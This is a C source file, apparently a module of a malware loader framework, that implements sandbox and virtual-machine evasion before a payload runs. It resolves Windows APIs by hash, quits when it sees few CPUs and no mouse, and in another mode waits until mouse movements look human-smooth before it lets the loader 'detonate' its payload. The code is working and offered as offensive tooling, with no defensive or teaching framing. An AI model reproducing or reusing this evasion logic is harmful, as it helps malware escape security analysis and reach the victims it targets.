#include "windows.h"
#include "arsenal/vmdetection.h"
#include "hook_context.h"
#include "loader_types.h"
#include "lib/hashing.h"
#include "lib/winapi.h"
#include "lib/functiondefs.h"
#include "lib/log.h"
#include "config.h"

#if VMDETECTION == VMDETECTION_SPECS
Result DetectVirtualEnvironment(PInstance inst) {
    GETSYSTEMINFO pGetSystemInfo = (GETSYSTEMINFO)xGetProcAddressByHash(xGetModuleHandleByHash(KERNEL32_HASH), GETSYSTEMINFO_HASH);
    GETSYSTEMMETRICS pGetSystemMetrics = (GETSYSTEMMETRICS)xGetProcAddressByHash(xGetModuleHandleByHash(USER32_HASH), GETSYSTEMMETRICS_HASH);

    if (!pGetSystemInfo || !pGetSystemMetrics) return RESULT_APP("failed to resolve virtual-environment check APIs");

    SYSTEM_INFO si;
    pGetSystemInfo(&si);

    BOOL few_cpus = si.dwNumberOfProcessors <= 2;
    BOOL no_mouse = pGetSystemMetrics(SM_MOUSEPRESENT) == 0;

    if (few_cpus && no_mouse) ExitProcess(0);

    return RESULT_OK;
}

#elif VMDETECTION == VMDETECTION_MOUSE

// Math constants (do not change the following values)
#define PI 3.14159265358979323846
#define M_PI_4 (PI / 4.0)
#define PRECISION 0.001
#define NANVALUE 99999

// How smooth the mouse movement should be (lower values means more smoothnes)
#define SMOOTHNES_THRESHOLD 49
// How many points we record in the recording routine (generally don't change this value)
#define NUM_POINTS_RECORDED 6
// How many times we need to record the movement
#define SMOOTHNES_COUNTER_THRESHOLD 4

/* Sleeps */
// How much time (in ms) to delay between recordings (increasing this number means it takes more time to detonate payload)
#define SLEEP_AFTER_ROUTINE 1000
// How much time (in ms) to delay between two mouse movements to start recording (generally don't change this value)
#define SLEEP_BETWEEN_TWO 100
// How much time (in ms) to delay between recording two points (generally don't change this value)
#define SLEEP_BETWEEN_RECORDED_POINTS 45

// no touchy from here on
#ifdef __cplusplus
extern "C" {
#endif
int _fltused = 0;
#ifdef __cplusplus
}
#endif

int smoothnesCounter = 0;

/*  The following three are custom math functions. They are generally good enough approximations.
 *   I purposefully avoid using any functions from the CRT or standard lib so this is max portable.
 */
double cfabs(double x) {
    if (x < 0)
        return x * -1;
    else
        return x;
}

double FastArcTan(double x) { return M_PI_4 * x - x * (cfabs(x) - 1) * (0.2447 + 0.0663 * cfabs(x)); }

double atan2_custom(double y, double x) {
    if (x > 0) {
        return FastArcTan(y / x);
    } else if (x < 0 && y >= 0) {
        return FastArcTan(y / x) + PI;
    } else if (x < 0 && y < 0) {
        return FastArcTan(y / x) - PI;
    } else if (x == 0 && y > 0) {
        return PI / 2;
    } else if (x == 0 && y < 0) {
        return -PI / 2;
    } else {
        return NANVALUE;
    }
}

/* Calculates the angle between two points. */
double CalculateAngle(POINT p1, POINT p2) {
    double angle = atan2_custom(p2.y - p1.y, p2.x - p1.x);
    if (angle == NANVALUE) return 0;

    angle = angle * 180 / PI;
    if (angle < 0) angle += 360;
    return angle;
}

/* Compare two points.
 *
 * Function returns TRUE if the points are the same and FALSE if they are different.
 */
BOOL comparePoints(POINT p1, POINT p2) {
    if (cfabs(p1.x - p2.x) < PRECISION) {
        if (cfabs(p1.y - p2.y) < PRECISION) return TRUE;
    }
    return FALSE;
}

Result DetectVirtualEnvironment(PInstance inst) {
    DINFO("Running mouse movement detection anti sandboxing");
    for (;;) {
        POINT p1, p2;

        // Here we record two points
        GetCursorPos(&p1);
        Sleep(SLEEP_BETWEEN_TWO);
        GetCursorPos(&p2);

        // If the two recorded points are the same no mouse movement is detected meaning the recording routine won't run.
        if (!comparePoints(p1, p2)) {
            POINT points[NUM_POINTS_RECORDED];
            double angles[NUM_POINTS_RECORDED];
            BOOL flag = TRUE;

            // Recording routine (here we record a couple points separeted by an interval)
            for (int i = 0; i < NUM_POINTS_RECORDED; i++) {
                POINT p;
                GetCursorPos(&p);
                points[i] = p;
                Sleep(SLEEP_BETWEEN_RECORDED_POINTS);
            }

            // Check if all the points are different (if they aren't ignore them)
            for (int i = 0; i < NUM_POINTS_RECORDED - 1; i++) {
                for (int j = i + 1; j < NUM_POINTS_RECORDED; j++) {
                    if (comparePoints(points[i], points[j])) flag = FALSE;
                }
            }

            // Calculate angles
            for (int i = 0; i < NUM_POINTS_RECORDED - 1; i++) angles[i] = CalculateAngle(points[i], points[i + 1]);

            // Check if all the angles are different (if they aren't ignore the recorded points)
            for (int i = 0; i < NUM_POINTS_RECORDED - 2; i++) {
                for (int j = i + 1; j < NUM_POINTS_RECORDED - 1; j++) {
                    if (cfabs(angles[i] - angles[j]) < PRECISION) flag = FALSE;
                }
            }

            // If the checks pass calculate the variance of the recorded angles
            if (flag) {
                double average, variance, sum = 0, sum1 = 0;
                for (int i = 0; i < NUM_POINTS_RECORDED - 1; i++) sum = sum + angles[i];
                average = sum / (NUM_POINTS_RECORDED - 1.0);
                for (int i = 0; i < NUM_POINTS_RECORDED - 1; i++) sum1 = sum1 + (angles[i] - average) * (angles[i] - average);
                variance = sum1 / (NUM_POINTS_RECORDED - 1.0);

                // If the variance is below a threshold (meaning the movement was smooooth) increase the counter
                if (variance < SMOOTHNES_THRESHOLD) smoothnesCounter++;
            }

            // After observing multiple smooooth mouse movements we can detonate :D
            if (smoothnesCounter >= SMOOTHNES_COUNTER_THRESHOLD) break;
        }
        Sleep(SLEEP_AFTER_ROUTINE);
    }
    DSUCC("Mouse movement check passed! Continue...");
    return RESULT_OK;
}

#else
Result DetectVirtualEnvironment(PInstance inst) { return RESULT_OK; }
#endif

Result vm_detection_hook(const HookContext *ctx) { return DetectVirtualEnvironment(ctx->instance); }
